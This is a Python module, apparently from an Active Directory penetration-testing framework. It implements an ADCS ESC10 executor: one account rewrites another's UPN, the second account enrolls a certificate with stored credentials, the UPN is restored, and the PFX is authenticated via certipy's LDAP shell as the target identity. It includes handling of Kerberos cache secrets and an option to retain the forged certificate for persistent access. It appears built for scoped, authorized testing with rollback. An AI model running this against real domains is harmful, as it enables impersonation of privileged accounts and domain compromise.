"""ESC10: account A rewrites account B's UPN; B enrolls the certificate.

The second identity comes from the private credential store. Only its public
selector enters plans and receipts. A remains the writer and rollback actor;
B is the enrollee. Both accounts are operator selected and must belong to the
scoped domain. The Schannel bind, rather than a registry assumption, proves the
target mapping after B's UPN has been independently restored.
"""
from __future__ import annotations

import base64
import binascii
import os
import tempfile
from contextlib import contextmanager
from pathlib import Path

from ..credential_store import CredentialStore
from ..identity import CredentialScopeError, derive_config, resolve_credential
from ..recommend import ParamSpec, values
from .adcs_esc10 import ADCSESC10Executor


def _bare_account(value):
    return (None if isinstance(value, str) and value.strip() == value and value
            and "@" not in value and "\\" not in value
            and not any(ord(ch) < 32 for ch in value) else
            "supply a bare account name")


class ADCSESC10AccountRewriteExecutor(ADCSESC10Executor):
    technique = "ADCS-ESC10-ACCOUNT-REWRITE"
    verified_recipe = True  # scored lab fixture with disposable B and restored Schannel setting
    recipe_ref = ("Lab-fixture-verified ESC10 separate-account Schannel path: account A writes B's UPN, "
                  "B enrolls with a selected private credential, A restores B's "
                  "original UPN, and the PFX must bind as the target over LDAPS")

    def param_specs(self, ctx, finding):
        return super().param_specs(ctx, finding) + [
            ParamSpec("account", "free", "Bare account B whose UPN A may change.",
                      (finding.entity or {}).get("account"),
                      "A and B must be distinct in the scoped domain.",
                      validator=_bare_account),
            ParamSpec("account_credential", "free",
                      "Private credential-store selector for account B.",
                      (finding.entity or {}).get("account_credential"),
                      "Use creds list to select B's password, hash, AES key, or cache."),
        ]

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"account A reads the original UPN of {v['account']}",
            f"account A temporarily sets {v['account']}'s UPN to the target",
            f"account B enrolls on {v['ca']} / {v['template']} using a private stored credential",
            "account A restores B's original UPN and reads it back",
            "certipy-ad auth -pfx *** -ldap-shell (Schannel must map to target)",
            ("RETAIN: store the proved PFX; keep B's original UPN restored"
             if ctx.config.retain_access else
             "ROLLBACK: destroy issued PFX; keep B's original UPN restored"),
        ]

    @contextmanager
    def _identity_binding(self, ctx, v):
        cfg = ctx.config
        account = v["account"]
        if not cfg.has_credentials() or not account or not v["account_credential"]:
            raise CredentialScopeError("account_credential_unavailable")
        if self._sam(account).casefold() == self._sam(cfg.username).casefold():
            raise CredentialScopeError("account_must_differ_from_writer")
        entry = resolve_credential(CredentialStore.from_config(cfg),
                                   v["account_credential"])
        if (entry["domain"].casefold() != cfg.domain.casefold()
                or self._sam(entry["principal"]).casefold() != account.casefold()):
            raise CredentialScopeError("account_credential_mismatch")
        enroller = derive_config(cfg, entry)
        writer_auth = self._victim_auth(cfg)
        enroller_auth = self._victim_auth(enroller)
        if entry["secret_type"] != "ccache":
            # A may have been selected from a Kerberos cache. Its process-wide
            # KRB5CCNAME must not bleed into B's password/hash enrollment.
            yield account, writer_auth, enroller_auth, {"KRB5CCNAME": None}
            return
        try:
            material = base64.b64decode(entry["value"], validate=True)
        except (binascii.Error, ValueError, TypeError) as exc:
            raise CredentialScopeError("account_credential_invalid_cache") from exc
        if not material:
            raise CredentialScopeError("account_credential_invalid_cache")
        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix=".esc10-enroller-",
                                         dir=ctx.output_dir) as directory:
            cache = Path(directory) / "enroller.ccache"
            with os.fdopen(os.open(cache, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600),
                           "wb") as fh:
                fh.write(material)
            yield account, writer_auth, enroller_auth, {"KRB5CCNAME": str(cache)}

    def execute(self, ctx, finding, params):
        try:
            return super().execute(ctx, finding, params)
        except CredentialScopeError:
            return self._artifact(
                [], {"classifier": "not_required", "op": None},
                {"applied": False, "rollback": {"performed": False,
                                                "method": None, "verified": False}},
                None, False, ["account_credential_unavailable"])
